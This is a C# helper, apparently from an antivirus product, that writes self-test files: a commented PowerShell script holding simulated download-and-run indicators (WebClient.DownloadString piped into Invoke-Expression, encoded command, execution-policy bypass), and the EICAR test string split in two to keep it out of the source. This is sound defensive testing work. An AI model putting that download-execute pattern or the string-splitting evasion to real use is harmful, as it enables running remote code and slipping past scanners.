using System.Text;

namespace SentinelGuard.Core.Services;

/// <summary>
/// Safe Self-Test Sample Generator (Benign Heuristic & EICAR Samples).
/// Note: EICAR test files may also be caught immediately by Windows Defender if Defender real-time
/// protection is active, which is expected; we also provide a custom benign SentinelGuard heuristic
/// test script (.ps1) that reliably validates L1 Script + YARA-X + Quarantine without needing to
/// disable Windows Defender.
/// </summary>
public static class EicarTestHelper
{
    public static string CreateBenignHeuristicTestScript(string targetDirectory)
    {
        ArgumentException.ThrowIfNullOrWhiteSpace(targetDirectory);
        Directory.CreateDirectory(targetDirectory);
        var path = Path.Combine(targetDirectory, $"sentinel_self_test_{DateTime.Now:HHmmss_fff}_{Guid.NewGuid().ToString("N")[..4]}.ps1");

        // Completely benign commented PowerShell test file containing signature keywords
        // so L1 Script Heuristics + YARA-X detect it safely without executing anything.
        var content = """
            # ====================================================================
            # SentinelGuard Benign Self-Test Script (DO NOT EXECUTE - HARMLESS)
            # Purpose: Verify L1 Script Heuristics, YARA-X, and Quarantine Vault
            # ====================================================================
            Write-Host "SentinelGuard benign test sample."
            # Simulated indicators inside comments for safe static detection testing:
            # $wc = New-Object System.Net.WebClient
            # Invoke-Expression ($wc.DownloadString('https://example.invalid/test'))
            # -EncodedCommand VGVzdA== -ExecutionPolicy Bypass
            """;

        File.WriteAllText(path, content, Encoding.UTF8);
        return path;
    }

    public static string CreateEicarTestFile(string targetDirectory)
    {
        ArgumentException.ThrowIfNullOrWhiteSpace(targetDirectory);
        Directory.CreateDirectory(targetDirectory);
        var path = Path.Combine(targetDirectory, $"eicar_test_{DateTime.Now:HHmmss_fff}_{Guid.NewGuid().ToString("N")[..4]}.txt");
        // Assembled dynamically at runtime so source/binary never stores literal EICAR
        string p1 = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$";
        string p2 = "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
        File.WriteAllText(path, p1 + p2, Encoding.ASCII);
        return path;
    }
}
